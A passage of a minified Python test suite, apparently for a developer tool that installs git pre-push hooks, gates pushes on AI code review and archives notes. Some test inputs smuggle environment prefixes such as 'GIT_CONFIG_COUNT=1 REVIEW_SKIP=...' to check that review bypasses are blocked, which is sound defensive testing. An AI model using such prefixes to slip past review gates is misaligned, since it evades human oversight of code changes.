  with _cl32.redirect_stderr(j):O=C.main([str(S),str(N),_S75],_before_cleanup_hook=_insert_in_displaced)
 finally:
  for ek,ev in((_S11,D),("HOME",K),(_S0,E)):
   if ev is None:os.environ.pop(ek,None)
   else:os.environ[ek]=ev
 assert O==0 and(N/_J7).read_text()=="NEW32\n";z=list(st32_dir.rglob("concurrent_child.txt"));assert z and z[0].read_text()=="KEEP_CHILD\n";assert "warning:" in j.getvalue().lower();n=tp/"tx-h32";A=dict(_ec(n),WB_INSTALL_TX_ID="live-tx-32");assert _rc0([str(REPO/_S5)],A);h=n/_S18;assert h.is_file();x=_run_t([str(REPO/_S5)],_ec(n));assert x.returncode!=0 and h.is_file();assert _rc0([str(REPO/_S5),_A4],A)and not h.exists();Q=tp/"b32.git";a=tp/"code/p32";a.parent.mkdir(parents=True,exist_ok=True);_init_bare(Q,c);_g(b,tp,c,"init","-q","-b","main",str(a));_setup_repo_cfg(a,Q,c);(a/_S17).mkdir();g=_S12;_stub(a/_H9,g);(a/_M6).write_bytes(b"glTF_CUBE_V1");(a/"scene_glb_manifest.json").write_text(json.dumps({"files":[_M6]})+"\n");_gac(a,c,"init",".");_push_seed(a,c,"main");assert _wbv32.verify_committed_tree_manifests(str(a),check_disk_hashes=True)["ok"];(a/_M6).write_bytes(b"CORRUPTED_ON_DISK");assert not _wbv32.verify_committed_tree_manifests(str(a),check_disk_hashes=True)["ok"];(a/_M6).unlink();assert not _wbv32.verify_committed_tree_manifests(str(a),check_disk_hashes=True)["ok"];s=tp/"ext_cube.glb";s.write_bytes(b"glTF_CUBE_V1");(a/_M6).symlink_to(s);assert not _wbv32.verify_committed_tree_manifests(str(a),check_disk_hashes=True)["ok"];(a/_M6).unlink();(a/_M6).write_bytes(b"glTF_CUBE_V1");t=tp/"ext_h1\next_h2";_g(b,a,c,_S31,_S37,_S2,str(t));assert _run_t([f,_S38,_S30,str(a)],c).returncode!=0;_g(b,a,c,_S31,_S37,_S89,_S2);d=tp/"bad-ghome";d.mkdir();_g(b,tp,dict(c,HOME=str(d)),_S31,_S92,str(d/_S45),_S2,"/tmp/gh1\n/tmp/gh2");i=False
 try:_wbv32.resolve_global_configured_hooks_dir(d)
 except RuntimeError:i=True
 assert i;G=tp/"wt32-linked";_g(b,a,c,_S58,"add","-q","-b","wt32-br",str(G),"main");_g(b,a,c,_S31,_S37,_S2,str((a/_S17).resolve()));assert _rc0([f,_S38,_S30,str(G)],c);assert(a/_H9).read_text()==g;assert not list((a/_S17).glob(_D3));assert(a/".git/wb-hooks/pre-push").is_file();_run_ok([f,_S20,_S30,str(G)],c,capture_output=True);_g(b,a,c,_S31,_S37,_S89,_S2);_stub(a/_S40,"#!/bin/sh\necho BLOCK_BY_ORIG >&2\nexit 1\n");assert _rc0([f,_S38,_S30,str(a),_S16],c);o=a/".git/hooks/pre-push.wb-chained";o.unlink();m=tp/"allow-push.sh";_stub(m,_S12);o.symlink_to(m);(a/"c32.rs").write_text("pub fn c32() {}\n");_gac(a,c,"c32","c32.rs");_stub_cdx_ok(tp);assert _rc0([e,_S9,_A0,_S32,"code",_S33,"g",_S30,str(a),_S35,_S1],c);k=_run_t([b,"-C",str(a),"push",_S34,"main"],c);assert k.returncode!=0 and "symlink" in k.stderr.lower();o.unlink();_stub(o,_S12);_run_ok([f,_S20,_S30,str(a)],c,capture_output=True);(a/_S40).unlink(missing_ok=True);_g(b,a,c,_B8,_A6,_S48);l=tp/"notes32.md";l.write_text("Addressed R1.\n");_g(b,a,c,_S21,"-q","-b",_T7,_S48);(a/_J9).write_text("# v1\n");_gac(a,c,"r1 bad",_J9)
 for H in("No verdict header here","Verdict: ISSUES\n"):_stub(tp/_S57,f"#!/bin/sh\ncat >/dev/null\nprintf {H!r}\n");assert _rc0([e,_S9,_A0,_S32,"code",_S33,"g",_S30,str(a),_S35,_S1],c)
 _stub(tp/_S57,"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n### Major\\n- Still major at a:1\\n'\n");assert _rc0([e,_S9,_A0,_S32,"code",_S33,"g",_S30,str(a),_S35,_S1,_S73,"2",_S84,str(l)],c);_g(b,a,c,_S21,"-q","main");_g(b,a,c,_K8,_H1,_T7);assert _run_t([b,"-C",str(a),"push",_S34,"main"],c).returncode!=0;_g(b,a,c,_B8,_A6,_S48);_g(b,a,c,_S21,"-q",_T7);assert _rc0([e,_S9,_A0,_S32,"code",_S33,"g",_S30,str(a),_S35,_S1],c);_g(b,a,c,_B8,_A6,_S48);(a/_J9).write_text("# completely unrelated feature touching README\n");_gac(a,c,"unrelated rewrite",_J9);assert _rc0([e,_S9,_A0,_S32,"code",_S33,"g",_S30,str(a),_S35,_S1,_S73,"2",_S84,str(l)],c);_g(b,a,c,_S21,"-q","main");_g(b,a,c,_K8,_H1,_T7);assert _run_t([b,"-C",str(a),"push",_S34,"main"],c).returncode!=0;_g(b,a,c,_B8,_A6,_S48);_g(b,a,c,_S21,"-q","-b","big-glbs",_S48);I=b"\x00"*(8_700_000)
 for gi in range(3):(a/f"big_{gi}.glb").write_bytes(b"glTF\x00\x02"+bytes([gi])+I)
 (a/"extless_tool").write_text(_P2);_gac(a,c,"big glbs",".");R=tp/"cf32.log";J=tp/"wg32";J.mkdir();_stub(J/"git",f"#!/usr/bin/env python3\nimport os, sys\nif 'cat-file' in sys.argv: open({str(R)!r}, 'a').write('1\\n')\nos.execv({b!r}, [{b!r}] + sys.argv[1:])\n");u=os.environ.get("PATH","");os.environ["PATH"]=f"{J}:{u}"
 try:_r32,_b32,_c32,U,V,T=M.read_diff_detailed(str(a),_S1)
 finally:os.environ["PATH"]=u
 assert T and len(R.read_text().splitlines())==1;v=tp/"up32.git";_init_bare(v,c);_g(b,a,c,_B1,"add",_E2,str(v));_g(b,str(a),dict(c,REVIEW_SKIP="seed"),"push","-q",_E2,"main");_g(b,a,c,_S31,_S97,"base");_g(b,a,c,_S21,"-q","-b","fork-feat",_B6);(a/"fork.rs").write_text("pub fn fk() {}\n");_gac(a,c,"fk","fork.rs");_stub_cdx_ok(tp);assert _rc0([e,_S9,_A0,_S32,"code",_S33,"g",_S30,str(a),_S35,"upstream/main...HEAD"],c);_g(b,a,c,_S31,"branch.fork-feat.merge","refs/heads/custom-other");q=_run_t([w],c,input=json.dumps({_S13:"s32","cwd":str(a),_S19:"Bash",_S15:{_S36:_S24}}));assert "deny" in q.stdout;_g(b,a,c,_S31,"branch.fork-feat.merge","refs/heads/main");_g(b,str(a),dict(c,REVIEW_SKIP="seed"),"push","-q",_E2,"upstream/main:refs/heads/fork-feat");y=_run_t([w],c,input=json.dumps({_S13:"s32","cwd":str(a),_S19:"Bash",_S15:{_S36:_S24}}));assert "deny" in y.stdout;_g(b,str(a),dict(c,REVIEW_SKIP="seed"),"push","-q",_E2,":refs/heads/fork-feat");_push_seed(a,c,"fork-feat");r=_run_t([w],c,input=json.dumps({_S13:"s32","cwd":str(a),_S19:"Bash",_S15:{_S36:_S24}}));assert r.stdout=="";B=tp/"vault32";(B/"Projects").mkdir(parents=True);(B/"Projects/T32.md").write_text("# T32\n\n## Next session (start here)\n\n### 2026-12-26\n- keep\n\n### 2026-12-20\n- arch\n");(B/"Projects/T32 - History.md").write_text("# T32 - History\n\n## Archived Next-Session Blocks\n\nUnparsed stray line\n```md\n### 2026-12-20\n- arch\n```\n");L,F=_wbvault32.compact_project(B,"T32");assert L==2 and "ambig" in F.lower()
def test_r33_reg(tmp_path:Path):
 c=tmp_path;import sys as _sys
 for s in(str(REPO),str(REPO/"lib")):
  if s not in _sys.path:_sys.path.insert(0,s)
 import install as inst_mod33;import wbvault as _wbvault33;import wbverify as _wbv33;j=_load_script("arch_r33",REPO/"bin"/_S14);t=_load_script("wbs_r33",REPO/"bin"/_S27);u=os.open("/",os.O_RDONLY|getattr(os,"O_DIRECTORY",0))
 try:assert j._is_dirfd_mount_crossing(u,"proc")is True
 finally:os.close(u)
 b=_ec(c);e=REAL_GIT;m=c/"code/pre-ptc-repo";m.parent.mkdir(parents=True,exist_ok=True);_g(e,c,b,"init","-q","-b","main",str(m));_stub(m/_S25,_S12);_inst_ok(b);assert _wbv33.find_shadowed_special_local_hooks(m)==[];assert _wbv33._is_active_managed_pre_push(m/_S40);g=c/"s33-lab";g.mkdir();(g/_J7).write_text("NEW33\n");f=c/"vault/Plans/d33-out";(f/"mounted_sub").mkdir(parents=True);(f/"mounted_sub/mnt_file.txt").write_text("MOUNTED_DATA\n");v=c/"st33";C=j._is_dirfd_mount_crossing;_x,aa,_y=os.environ.get(_S11),os.environ.get("HOME"),os.environ.get(_S0);os.environ[_S11],os.environ["HOME"],os.environ[_S0]=str(c/_A1),str(c),str(v)
 try:j._is_dirfd_mount_crossing=lambda pfd,nm,*a:(nm=="mounted_sub")or C(pfd,nm,*a);_r=j.main([str(g),str(f),_S75]);assert _r==2 and(f/"mounted_sub/mnt_file.txt").read_text()=="MOUNTED_DATA\n";B=[False];j._is_dirfd_mount_crossing=lambda pfd,nm,*a:(B[0]and nm=="mounted_sub")or C(pfd,nm,*a);_p=j.main([str(g),str(f),_S75],_before_cleanup_hook=lambda:B.__setitem__(0,True));assert _p==0;assert list(v.rglob("mnt_file.txt"))
 finally:
  j._is_dirfd_mount_crossing=C
  for w,x in((_S11,_x),("HOME",aa),(_S0,_y)):
   if x is None:os.environ.pop(w,None)
   else:os.environ[w]=x
 n=_lbin(c,_S6);af=_lbin(c,_S7);y=str(c/".local/share/factorio-workbench/hooks/review-gate.sh");_stub_cdx_ok(c);z=c/"plan33.md";z.write_text("# Plan\n");assert _rc0([n,_S9,_A0,_S32,"plan",_S33,"p",_S92,str(z)],dict(b,CLAUDE_SESSION_ID="s33",ORCA_PANE_KEY="p33",WB_HOOK_ADAPTER=_E4));_v=_run_t([y],dict(b,CLAUDE_SESSION_ID="s33"),input=json.dumps({_S13:"s33",_S19:"Bash",_S15:{_S36:_S72}}));assert "deny" in _v.stdout;_j=_run_t([y],dict(b,ORCA_PANE_KEY="p33",WB_HOOK_ADAPTER=_E4),input=json.dumps({_G0:_H6,"conversationId":"c33","toolCall":{"name":_T4,"args":{"CommandLine":_S72}}}));assert "deny" in _j.stdout;_q=c/("d"*120)/("e"*120)/("f"*120)/("g"*120)/("h"*120);_q.mkdir(parents=True);p=_q/"real-pre-push";_stub(p,_S12);l=c/"hd33";l.mkdir();(l/_S3).symlink_to(p);o=c/"ext-h33";o.mkdir();_stub(o/_S3,_S12);_wbv33.install_pre_push_hook_at(l,af,external_hooks_dir=str(o));assert(l/_S3).stat().st_size>1100;al,am=_wbv33._read_recorded_chained_kind_and_target(l/_S3);assert al=="symlink" and am==str(p);assert _wbv33._read_recorded_external_hooks_dir(l/_S3)==str(o);ak=c/"b33.git";d=c/"code/p33";_init_bare(ak,b);_g(e,c,b,"init","-q","-b","main",str(d));_setup_repo_cfg(d,ak,b);(d/"small.rs").write_text("pub fn s() {}\n");_gac(d,b,"init",".");_push_seed(d,b,"main");_g(e,d,b,_S21,"-q","-b","feat33",_S48);(d/"small.rs").write_text("pub fn s2() {}\n");_gac(d,b,"s2","small.rs");_stub(c/_S57,"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: OK\\n### Major\\n- Contradictory major at small.rs:1\\n'\n");assert _rc0([n,_S9,_A0,_S32,"code",_S33,"g",_S30,str(d),_S35,_S1],b);_g(e,d,b,_S21,"-q","main");_g(e,d,b,_K8,_H1,"feat33");assert _run_t([e,"-C",str(d),"push",_S34,"main"],b).returncode!=0;_g(e,d,b,_B8,_A6,_S48);_g(e,d,b,_S21,"-q","feat33");_stub(c/_S57,"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n### Major\\n- Item at small.rs:1\\n'\n");assert _rc0([n,_S9,_A0,_S32,"code",_S33,"g",_S30,str(d),_S35,_S1],b);(d/"new_subsystem.rs").write_text("pub fn big_unreviewed_expansion() {}\n");_gac(d,b,"expand","new_subsystem.rs");_u=c/"notes33.md";_u.write_text("codex:F1: Fixed.\n");assert _rc0([n,_S9,_A0,_S32,"code",_S33,"g",_S30,str(d),_S35,_S1,_S73,"2",_S84,str(_u)],b);_g(e,d,b,_S21,"-q","main");_g(e,d,b,_K8,_H1,"feat33");assert _run_t([e,"-C",str(d),"push",_S34,"main"],b).returncode!=0;h=c/"vault33";(h/"Projects").mkdir(parents=True);(h/_T0).write_text("# Chron\n\n## Next session (start here)\n\n### 2026-12-26\n- newest\n\n### 2026-12-18\n- older restored\n");(h/"Projects/Chron - History.md").write_text("# Chron - History\n\n## Archived Next-Session Blocks\n\n### 2026-12-22\n- middle existing\n");ag,_=_wbvault33.compact_project(h,"Chron");assert ag==0;_z=(h/"Projects/Chron - History.md").read_text();assert _z.index("2026-12-22")<_z.index("2026-12-18");(h/_T0).write_text("# Chron\n\n## Next session (start here)\n\n### 2026-12-27\n- top\n\n### 2026-12-24\n- next\n");assert _wbvault33.compact_project(h,"Chron")[0]==0;(h/_T0).write_text("# Chron\n\n## Next session (start here)\n\n- **2026-12-28 | Bullet**\n- **2026-12-25 | Mixed bullet**\n");assert _wbvault33.compact_project(h,"Chron")[0]==2;k=c/"shared33.json";k.write_text('{"v": 1}\n');inst_mod33._ACTIVE_PRE_SNAPSHOT={str(k):inst_mod33._snapshot_single_path(k)};inst_mod33._ACTIVE_POST_STATES={}
 try:
  k.write_text('{"v": 2}\n');inst_mod33._record_post_state(k);k.write_text('{"v": 999}\n');_k=False
  try:inst_mod33._assert_shared_config_unchanged(k)
  except RuntimeError:_k=True
  assert _k
 finally:inst_mod33._ACTIVE_PRE_SNAPSHOT=None;inst_mod33._ACTIVE_POST_STATES=None
 i=c/"fake-snap";(i/"bin").mkdir(parents=True);q=i/"bin/blender";_stub(q,_S12)
 for ae,A in(("rev1","4.3.0"),("rev2","4.4.0")):(i/"blender"/ae/"meta").mkdir(parents=True);(i/"blender"/ae/"meta/snap.yaml").write_text(f"name: blender\nversion: {A}\n")
 r=i/"blender/current";r.symlink_to(i/"blender/rev1");ab=t._exe_fingerprint(str(q),snap_root=str(i));r.unlink();r.symlink_to(i/"blender/rev2");ac=t._exe_fingerprint(str(q),snap_root=str(i));assert ab!=ac
def test_r34_reg(tmp_path):
 b=tmp_path;import sys as _sys,time as _t34
 for t in(str(REPO),str(REPO/'lib')):
  if t not in _sys.path:_sys.path.insert(0,t)
 import wbclean as _wbclean34;import wbvault as _wbvault34;import wbverify as _wbv34;h=_load_script('arch_r34',REPO/'bin'/_S14);i=_load_script('cr_r34',REPO/'bin'/_S6);k=b/'m34';(k/'sub').mkdir(parents=True);(k/'sub/f.txt').write_text('MNT\n');_q=h._linux_statx_mnt_info;f=os.open(str(k),os.O_RDONLY|getattr(os,'O_DIRECTORY',0))
 try:h._linux_statx_mnt_info=lambda*a,**kw:(None,False);assert h._is_dirfd_mount_crossing(f,'sub')is True
 finally:h._linux_statx_mnt_info=_q;os.close(f)
 l=b/'h-rb34';m=_ec(l);j=REAL_GIT;c=l/'code/p-rb';c.parent.mkdir(parents=True,exist_ok=True);_g(j,b,m,'init','-q','-b','main',str(c));_stub(c/_S25,_S12);_r=_run_t([str(REPO/_S5),_S70],dict(m,WB_SIMULATE_CHECK_FAIL='1'));assert _r.returncode!=0;assert not(l/_S54).exists();assert not(c/_S40).exists();assert not(c/_D4).exists();assert _run_t([j,'-C',str(c),_S31,_S37,_A3,_S2],m).returncode!=0;assert(c/_S25).is_file();g=b/'h-lk34';n=_ec(g);o=g/'code/01-ok';p=g/'code/02-locked'
 for q in(o,p):q.parent.mkdir(parents=True,exist_ok=True);_g(j,b,n,'init','-q','-b','main',str(q));_stub(q/_S25,_S12)
 (p/_S65).write_text(_Q8);_n=_run_t([str(REPO/_S5)],n);(p/_S65).unlink();assert _n.returncode!=0;assert not(g/_S45).exists()or 'hooksPath' not in(g/_S45).read_text();assert not(o/_S40).exists();assert _run_t([j,'-C',str(o),_S31,_S37,_A3,_S2],n).returncode!=0
 for u in('Verdict: OK\n### Major\nThe installer deletes existing hooks.\n','Verdict: OK\nMajor: broken check at a.py:1\n','Verdict: OK\n**Major**\nProse finding without bullet.\n'):assert not i._is_consistent_ok(u);vt,hb,_=i.evaluate_review_verdict([i.ReviewerOutcome(_A0,_A0,None,'ok',u,'',0.1)],1,'gemini');assert vt==_K4 and hb is True
 assert i._changed_paths_for_range(str(c),'bad_rev_1','bad_rev_2')is None;d=b/'vault34';(d/'Projects').mkdir(parents=True);v='# MixRev\n\n## Next session (start here)\n\n- **2026-12-26 | Keep bullet**\n- **2026-12-20 | Older bullet**\n';w='# MixRev - History\n\n## Archived Next-Session Blocks\n\n### 2026-12-28 Newer subheading\n- body\n';(d/'Projects/MixRev.md').write_text(v);(d/'Projects/MixRev - History.md').write_text(w);aa,_=_wbvault34.compact_project(d,'MixRev');assert aa==2;assert(d/'Projects/MixRev.md').read_text()==v and(d/'Projects/MixRev - History.md').read_text()==w;ab=_ec(b/'h34');_inst_ok(ab);ac=_lbin(b/'h34',_S7);e=b/'hd34';e.mkdir();x='/'.join(['seg_'+'x'*180]*12)+'/pre-push-real';(e/_S3).symlink_to(x);y=False
 try:_wbv34.install_pre_push_hook_at(e,ac)
 except(RuntimeError,ValueError):y=True
 assert y;assert(e/_S3).is_symlink()and os.readlink(e/_S3)==x;assert not list(e.glob(_D3));r=b/'clean-h34';s=r/_E5;s.mkdir(parents=True);(s/_B4).write_text(json.dumps({'ts':_t34.time()-500.0,'tx_id':'old','home':str(r)}));_wbclean34.clean_dev_caches(home_dir=r,tmp_dir=b/'empty-t34',dry_run=True);assert not(s/'.tx.lock').exists();z=_load_script('rg_r34',REPO/_F2/_D0);assert z.handle({'tool':_P3,_S36:'GIT_CONFIG_COUNT=1 REVIEW_SKIP="x" gh pr create --title t'})is not None;assert z.handle({'tool':_P3,_S36:'REVIEW_SKIP="one-line fix" gh pr create --title t'})is None

def test_r35_reg(tmp_path):
 tp=tmp_path;import io as _io,sys as _sys
 for I in(str(REPO),str(REPO/'lib')):
  if I not in _sys.path:_sys.path.insert(0,I)
 import wbverify as _wbv35;x=_load_script('arch_r35',REPO/'bin'/_S14);g=_load_script('cr_r35',REPO/'bin'/_S6);D=_load_script('rg_r35',REPO/_F2/_D0);b=REAL_GIT;E=tp/'h-g35';c=_ec(E);ug=E/'user-ghooks';ug.mkdir(parents=True);_stub(ug/_S3,"#!/bin/sh\necho 'USER_GLOBAL_PP_REJECT' >&2\nexit 1\n");_stub(ug/_P6,"#!/bin/sh\necho 'USER_GLOBAL_PC_REJECT' >&2\nexit 1\n");_run_ok([b,_S31,_S92,str(E/_S45),_S2,str(ug)],c);u=tp/'bg35.git';_init_bare(u,c);j=E/'code/p-glob';j.parent.mkdir(parents=True,exist_ok=True);_g(b,tp,c,'init','-q','-b','main',str(j));_setup_repo_cfg(j,u,c);(j/_E7).write_text('v1\n');_g(b,j,c,'add',_E7);_g(b,j,c,_S49,'--no-verify','-q','-m','init');_stub(j/_S25,_S12);_inst_ok(c);assert _run_t([b,'-C',str(j),_S31,_S37,_A3,_S2],c).returncode!=0;(j/_E7).write_text('v2\n');_g(b,j,c,'add',_E7);J=_run_t([b,'-C',str(j),_S49,'-m','c2'],c);assert J.returncode!=0 and 'USER_GLOBAL_PC_REJECT' in J.stderr;_g(b,j,c,_S49,'--no-verify','-q','-m','c2');K=_run_t([b,'-C',str(j),'push',_S34,'main'],dict(c,REVIEW_SKIP='test'));assert K.returncode!=0 and 'USER_GLOBAL_PP_REJECT' in K.stderr;n=tp/'h-tx35';i=dict(_ec(n),WB_INSTALL_TX_ID='tx35');k=n/'code/p-lockrb';k.parent.mkdir(parents=True,exist_ok=True);_g(b,tp,i,'init','-q','-b','main',str(k));_stub(k/_S25,_S12);assert _run_t([str(REPO/_S5)],i).returncode==0;(k/_S65).write_text(_Q8);O=_run_t([str(REPO/_S5),_A4],dict(i,WB_SIMULATE_CHECK_FAIL='1'));assert O.returncode!=0 and(n/_S54).is_file();assert(n/_S18).is_file();(k/_S65).unlink();P=_run_t([str(REPO/_S5),_A4],i);assert P.returncode!=0 and(not(n/_S54).exists());assert not(k/_S40).exists()and(not(k/_D4).exists());assert _run_t([b,'-C',str(k),_S31,_S37,_A3,_S2],i).returncode!=0;assert not(n/_S18).exists();Q,R,_=g.evaluate_review_verdict([g.ReviewerOutcome(_A0,_A0,None,'ok','Verdict: ISSUES\n### Major\n','',0.1)],2,'gemini',round2_eligible=True);assert Q==_K4 and R is True;q=tp/'h-r2e';d=_ec(q);_inst_ok(d);y=_lbin(q,_S6);r=tp/'br2e.git';_init_bare(r,d);f=q/'code/p-r2e';f.parent.mkdir(parents=True,exist_ok=True);_g(b,tp,d,'init','-q','-b','main',str(f));_setup_repo_cfg(f,r,d);(f/'x.txt').write_text('1\n');_gac(f,d,'c1','.');_push_seed(f,d,'main');(f/'x.txt').write_text('2\n');_gac(f,d,'c2','.');_stub(q/_S57,"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n- **Major:** fix x.txt:1\\n'\n");assert _rc0([y,_S9,_A0,_S32,'code',_S33,'g',_S30,str(f),_S35,_S1,_S73,'1'],d);o=tp/'r2e-notes.md';o.write_text('codex:F1: Resolved Major 1.\n');_stub(q/_S57,"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n### Major\\n'\n");assert _rc0([y,_S9,_A0,_S32,'code',_S33,'g',_S30,str(f),_S35,_S1,_S73,'2',_S84,str(o)],d);assert _run_t([b,'-C',str(f),'push',_S34,'main'],d).returncode!=0
 for v in('Verdict: OK trailing caveat','Verdict: OK\nI found a major issue in install.py that deletes user files.','Verdict: OK\nUnexplained commentary about install.py:42.','Verdict: OK\n### Major\n'):assert not g._is_consistent_ok(v);S,T,_=g.evaluate_review_verdict([g.ReviewerOutcome(_A0,_A0,None,'ok',v,'',0.1)],1,'gemini');assert S==_K4 and T is True
 assert g._is_consistent_ok('Verdict: OK\n### Blocker\nNone\n### Major\nNone\n');l=tp/'p-inc';_g(b,tp,c,'init','-q','-b','main',str(l));(l/'.git/broken.cfg').write_text('[bad\n');(l/'.git/config').write_text((l/'.git/config').read_text()+'\n[include]\n\tpath = broken.cfg\n');assert _wbv35.inspect_repo_local_hooks_fast(l)['indeterminate']is True;m=tp/'h-bad35';z=_ec(m);(m/'code/corrupt').mkdir(parents=True);(m/'code/corrupt/.git').write_text('gitdir: /nonexistent/gitdir\n');assert _run_t([str(REPO/_S5)],z).returncode!=0;assert not(m/_S45).exists()or 'hooksPath' not in(m/_S45).read_text();L=tp/'s35';L.mkdir();(L/_J7).write_text('NEW\n');F=tp/'vault35/Plans/d35';F.mkdir(parents=True);(F/'01_first.txt').write_text('FIRST\n');(F/_P9).write_text('SECOND\n');orig_ul=os.unlink;ul_calls=[0]
 def _mut_after_first_unlink(p_arg,*a,**kw):
  c=orig_ul(p_arg,*a,**kw)
  if str(p_arg)=='01_first.txt' and ul_calls[0]==0 and('dir_fd' in kw):ul_calls[0]+=1;b=os.open(_P9,os.O_WRONLY|os.O_TRUNC,dir_fd=kw['dir_fd']);os.write(b,b'MUTATED_MID_CLEANUP\n');os.close(b)
  return c
 s=_io.StringIO();G,N,H,C=(os.environ.get(_S11),os.environ.get('HOME'),os.environ.get(_S0),_sys.stderr);os.environ[_S11],os.environ['HOME'],os.environ[_S0],_sys.stderr=(str(tp/'vault35'),str(tp),str(tp/'st35'),s);os.unlink=_mut_after_first_unlink
 try:assert x.main([str(L),str(F),_S75])==0
 finally:
  os.unlink=orig_ul;_sys.stderr=C
  for U,V in((_S11,G),('HOME',N),(_S0,H)):
   if V is None:os.environ.pop(U,None)
   else:os.environ[U]=V
 A=s.getvalue();assert 'partial' in A.lower()and 'untouched' not in A.lower();assert any((p.read_text()=='MUTATED_MID_CLEANUP\n' for p in list((tp/'st35').rglob(_P9))+list((tp/'vault35').rglob(_P9))));B=tp/'h-ch35';e=_ec(B);w=tp/'bc35.git';_init_bare(w,e);h=B/'code/p-ch';h.parent.mkdir(parents=True,exist_ok=True);_g(b,tp,e,'init','-q','-b','main',str(h));_setup_repo_cfg(h,w,e);(h/'scripts').mkdir();_stub(h/'scripts/helper.sh','#!/bin/sh\necho HELPER_OK\n');_stub(h/_S40,'#!/bin/sh\n[ "$(basename "$0")" = "pre-push" ] || exit 11\n"$(dirname "$0")/../../scripts/helper.sh" || exit 12\necho ok > "$(dirname "$0")/ran-sibling.stamp"\nexit 0\n');(h/'f.txt').write_text('1\n');_gac(h,e,'init','.');_inst_ok(e);assert _rc0([_lbin(B,_S7),_S38,_S30,str(h)],e);assert _run_t([b,'-C',str(h),'push',_S34,'main'],dict(e,REVIEW_SKIP='t')).returncode==0;assert(h/'.git/hooks/ran-sibling.stamp').is_file();(h/_S69).write_text('0'*64+'  f.txt\n');_gac(h,e,'add m',_S69);M=subprocess.check_output([b,'-C',str(h),_S41,'HEAD:SHA256SUMS'],env=e).decode().strip();assert _wbv35._read_blobs_batched(str(h),[M],max_blob_bytes=4)is None;t=D.handle({'tool':_P3,_S36:'GIT_CONFIG_COUNT=1 gh pr create --title t'});assert t is not None and 'REVIEW_SKIP' not in t[_Q6]

def test_r36_reg(tmp_path:Path):
 tp=tmp_path;import sys as _sys,time as _t36
 for A in(str(REPO),str(REPO/'lib')):
  if A not in _sys.path:_sys.path.insert(0,A)
 import install as _inst36,wbclean as _wbc36,wbverify as _wbv36;e=_load_script('arch_r36',REPO/'bin'/_S14);b=REAL_GIT;h1=tp/'h1-36';h=dict(_ec(h1),WB_INSTALL_TX_ID='tx36');p1=h1/'code/p1';p1.parent.mkdir(parents=True,exist_ok=True);_g(b,tp,h,'init','-q','-b','main',str(p1));_stub(p1/_S25,_S12);assert _run_t([str(REPO/_S5)],h).returncode==0;(p1/_S65).write_text('lk\n');assert _run_t([str(REPO/_S5),_A4],dict(h,WB_SIMULATE_CHECK_FAIL='1')).returncode!=0;f=h1/_S18;B=json.loads(f.read_text());B['ts'] =_t36.time() -301.0;f.write_text(json.dumps(B));_wbc36.clean_dev_caches(home_dir=h1,tmp_dir=tp/'et36',dry_run=False);assert f.is_file();assert _run_t([str(REPO/_S5)],h).returncode!=0 and f.is_file();(p1/_S65).unlink();assert _run_t([str(REPO/_S5),_A4],_ec(h1)).returncode!=0;assert not f.exists()and(not(h1/_S54).exists())and(not(p1/_S40).exists());h2=tp/'h2-36';p=_ec(h2);p2=h2/'code/p2';p2.parent.mkdir(parents=True,exist_ok=True);_g(b,tp,p,'init','-q','-b','main',str(p2));_stub(p2/_S25,_S12);q=_wbv36.record_repo_hook_install;r=os.environ.copy()
 def _fail_rec_and_lock(*a, **kw):
  (p2/_S65).write_text('lk2\n');raise RuntimeError('simulated registry failure')
 _wbv36.record_repo_hook_install=_fail_rec_and_lock
 try:
  with _inproc_env(p):assert _inst36.main([_S38]) !=0
 finally:_wbv36.record_repo_hook_install=q
 assert(h2/_S54).is_file()and(h2/_S18).is_file();(p2/_S65).unlink();assert _run_t([str(REPO/_S5),_A4],p).returncode!=0;assert not(h2/_S54).exists()and(not(p2/_S40).exists());assert _run_t([b,'-C',str(p2),_S31,_S37,_A3,_S2],p).returncode!=0;k=tp/'p-many';_g(b,tp,h,'init','-q','-b','main',str(k));j=tp/'many-src';j.mkdir();g= []
 for i in range(2500):D=j/f'm_{i}.txt';D.write_text(f'manifest-{i}\n');g.append(str(D))
 z=subprocess.check_output([b,'-C',str(k),'hash-object','-w','--stdin-paths'],input=('\n'.join(g) +'\n').encode(),env=h).decode().splitlines();s=_wbv36._read_blobs_batched(str(k),z,timeout=10.0);assert s is not None and len(s) ==2500;o=tp/'s-mnt36';(o/'nested').mkdir(parents=True);(o/'nested/leak.txt').write_text('MOUNTED_SECRET\n');t=tp/'v36/Plans/out';l=e._linux_statx_mnt_info;e._linux_statx_mnt_info=lambda dfd,nm='': (200 if nm=='nested' else 100,nm=='nested')
 try:
  with _inproc_env(_ec(tp),{_S11:str(tp/'v36'),_S0:str(tp/'st36')}):assert e.main([str(o),str(t)]) ==2 and(not t.exists())
 finally:e._linux_statx_mnt_info=l
 m=tp/'h-lg36';c=_ec(m);_inst_ok(c);n=tp/'blg.git';_init_bare(n,c);d=m/'code/p-lg';d.parent.mkdir(parents=True,exist_ok=True);_g(b,tp,c,'init','-q','-b','main',str(d));_setup_repo_cfg(d,n,c)
 for E in range(550):(d/f'pad_{E:04d}.txt').write_text('x\n')
 (d/'scripts').mkdir();_stub(d/'scripts/helper.sh',_S12);(d/_G8).write_text('v1\n');_stub(d/_S40,'#!/bin/sh\n"$(dirname "$0")/../../scripts/helper.sh" || exit 21\nd=$(dirname "$0")\necho v2 > "$d/.st.tmp" && mv "$d/.st.tmp" "$d/state.txt"\nexit 0\n');_gac(d,c,'init550','.');assert _rc0([_lbin(m,_S7),_S38,_S30,str(d)],c);assert _run_t([b,'-C',str(d),'push',_S34,'main'],dict(c,REVIEW_SKIP='lg')).returncode==0;assert(d/_G8).read_text() =='v2\n';_run_ok([_lbin(m,_S76),'add','Private Lg Rule',_R1,'vulkan,shader',_J3,'PRIVATE_LG_ONLY_SECRET','--cwd',str(d)],c);v=str(m/'.local/share/factorio-workbench/hooks/memory-inject.py');w=_run_t([v],dict(c,WB_HOOK_ADAPTER=_A0,WB_ALLOW_UNTAGGED_MEMORIES='1'),input=json.dumps({_E3:_B2,_S13:'nc1',_A9:'check vulkan shader'}),cwd=str(d));assert 'PRIVATE_LG_ONLY_SECRET' not in w.stdout;_g(b,d,c,_S21,'-q','-b','side36');(d/'side36.txt').write_text('s\n');_gac(d,c,'side 